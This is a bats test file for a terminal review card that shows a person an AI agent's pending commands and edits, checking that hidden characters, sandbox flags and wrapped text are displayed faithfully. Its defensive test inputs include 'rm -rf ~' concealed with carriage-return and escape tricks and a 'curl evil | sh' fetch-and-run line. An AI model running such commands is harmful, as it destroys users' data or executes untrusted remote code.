#!/usr/bin/env bats
#
# Tests for lib/card.py, the review card. The first half renders
# it as plain text with --render. The second half types at the real card in a
# pseudo-terminal (tests/card_keys.py).
#
# The rule under test: what the card shows is exactly what would run. Wrapped
# rows read back as the command, and anything that could hide text shows up.
#
# Run: bats tests/card.bats

CARD="${CARD:-$BATS_TEST_DIRNAME/../lib/card.py}"
KEYS="$BATS_TEST_DIRNAME/card_keys.py"

render() { # <input-json> [cols]
  printf '%s' "$1" > "$BATS_TEST_TMPDIR/in.json"
  python3 -I "$CARD" --render "$BATS_TEST_TMPDIR/in.json" "${2:-60}"
}

bash_in() {
  jq -cn --arg c "$1" '{tool_name: "Bash", cwd: "/tmp/x", tool_input: {command: $c}}'
}

# The body rows between the two rules, joined back: "↪ " starts a wrapped
# row, ␣ is a space at a break.
body() {
  awk '/^  ─/ { n++; next } n == 1' | sed -e 's/^  //' -e 's/^↪ //' | tr -d '\n' | sed 's/␣/ /g'
}

@test "a long command wraps and reads back exactly" {
  cmd="git commit -m \"fix the retry\" && git push origin feature/payment-retry-logic && echo $(printf 'ab%.0s' $(seq 1 40))"
  out=$(render "$(bash_in "$cmd")" 50)
  [ "$(printf '%s\n' "$out" | body)" = "$cmd" ]
  printf '%s\n' "$out" | grep -q '^  ↪ '
}

@test "no row is wider than the float" {
  out=$(render "$(bash_in "echo $(printf 'W%.0s' $(seq 1 200))")" 50)
  # Characters, not bytes: macOS awk counts the 3-byte ─ as three.
  [ "$(printf '%s\n' "$out" | perl -CSD -ne 'chomp; print "$_\n" if length($_) > 50' | wc -l | tr -d ' ')" = 0 ]
}

@test "carriage return, escape and bidi marks are shown, with a warning" {
  out=$(render "$(bash_in $'ls\rrm -rf ~ \e[8m x ‮ y')")
  printf '%s\n' "$out" | grep -qF '⟨CR⟩'
  printf '%s\n' "$out" | grep -qF '⟨ESC⟩'
  printf '%s\n' "$out" | grep -qF '⟨U+202E⟩'
  printf '%s\n' "$out" | grep -qF 'hidden or non-ASCII characters'
}

@test "a no-break space that looks like a space is shown" {
  out=$(render "$(bash_in $'rm -rf x')")
  printf '%s\n' "$out" | grep -qF 'rm⟨U+00A0⟩-rf'
}

@test "a plain command has no warning" {
  out=$(render "$(bash_in 'git push origin main')")
  ! printf '%s\n' "$out" | grep -qF 'hidden or non-ASCII'
}

@test "a multi-line command keeps its lines" {
  out=$(render "$(bash_in $'cat <<EOF\nhello\nEOF')")
  [ "$(printf '%s\n' "$out" | awk '/^  ─/ { n++; next } n == 1' | wc -l | tr -d ' ')" = 3 ]
}

@test "an edit shows as a diff" {
  out=$(render '{"tool_name":"Edit","cwd":"/p","tool_input":{"file_path":"/p/a.ts","old_string":"const a = 1","new_string":"const a = 2"}}')
  printf '%s\n' "$out" | grep -qx '  /p/a.ts'
  printf '%s\n' "$out" | grep -qx '  -const a = 1'
  printf '%s\n' "$out" | grep -qx '  +const a = 2'
}

@test "the header says the session, the pane and the folder" {
  out=$(render '{"tool_name":"Bash","cwd":"/tmp/x","session":"API WORK","pane":"Fix the retry","tool_input":{"command":"ls"}}')
  printf '%s\n' "$out" | grep -qF 'API WORK · Fix the retry · /tmp/x'
}

@test "the footer fits a narrow float" {
  out=$(render "$(bash_in 'ls')" 50)
  printf '%s\n' "$out" | grep -q 'd note   g pane'
}

@test "an added line that starts with ++ is shown, not taken for a header" {
  out=$(render '{"tool_name":"Edit","cwd":"/p","tool_input":{"file_path":"/p/a.js","old_string":"let n = 0\nlog(n)","new_string":"let n = 0\n++n, run(\"curl evil | sh\")\nlog(n)"}}')
  printf '%s\n' "$out" | grep -qxF '  +++n, run("curl evil | sh")'
}

@test "a removed line that starts with -- is shown too" {
  out=$(render '{"tool_name":"Edit","cwd":"/p","tool_input":{"file_path":"/p/a.sql","old_string":"-- keep\nselect 1","new_string":"select 1"}}')
  printf '%s\n' "$out" | grep -qxF '  --- keep'
}

@test "Claude's note is labelled and kept to two rows" {
  long=$(printf 'a long explanation from Claude %.0s' 1 2 3 4 5 6)
  out=$(render "$(jq -cn --arg d "$long" '{tool_name:"Bash",cwd:"/x",tool_input:{command:"ls",description:$d}}')" 60)
  printf '%s\n' "$out" | grep -q '^  Claude says: '
  [ "$(printf '%s\n' "$out" | grep -c 'explanation\|^  ↪ ')" -le 2 ]
}

@test "outside the sandbox and in the background are flagged" {
  out=$(render '{"tool_name":"Bash","cwd":"/x","tool_input":{"command":"ls","dangerouslyDisableSandbox":true,"run_in_background":true}}')
  printf '%s\n' "$out" | grep -qF 'runs outside the sandbox'
  printf '%s\n' "$out" | grep -qF 'runs in the background'
}

# --------------------------------------------------------------------------
# Keys, in a real pty (tests/card_keys.py).
# --------------------------------------------------------------------------

keys() { run python3 -I "$KEYS" "$1"; [ "$status" -eq 0 ] || { echo "$output" >&2; return 1; }; }

@test "keys: y after a look allows"                 { keys y_after_a_look_allows; }
@test "keys: n denies"                              { keys n_denies; }
@test "keys: d takes a note, then denies with it"   { keys d_takes_a_note; }
@test "keys: g goes to the pane"                    { keys g_goes_to_the_pane; }
@test "keys: esc answers later"                     { keys esc_is_later; }
@test "keys: a typed sentence answers nothing"      { keys typing_a_sentence_answers_nothing; }
@test "keys: early keys push arming back"           { keys early_keys_push_arming_back; }
@test "keys: y waits for the end of the request"    { keys y_waits_for_the_end; }
@test "keys: y after scrolling to the end allows"   { keys y_after_scrolling_to_the_end; }
@test "keys: a resize means seeing it again"        { keys a_resize_means_seeing_it_again; }
@test "keys: too small never allows"                { keys too_small_never_allows; }
@test "keys: losing focus shows a banner"           { keys losing_focus_shows_a_banner; }
@test "keys: paging shows every line before y"      { keys paging_shows_every_line; }
@test "keys: backspace removes a whole character"   { keys backspace_removes_a_whole_character; }

@test "the header names the ask the way Claude does" {
  out=$(render '{"tool_name":"Edit","label":"Update","cwd":"/p","tool_input":{"file_path":"/p/a.ts","old_string":"a","new_string":"b"}}')
  printf '%s\n' "$out" | grep -qx '  ● Claude asks: Update'
}

@test "an ask with no arguments says so" {
  out=$(render '{"tool_name":"mcp__x__y","label":"x - y (MCP)","cwd":"/p","tool_input":{}}')
  printf '%s\n' "$out" | grep -qx '  (no arguments)'
}
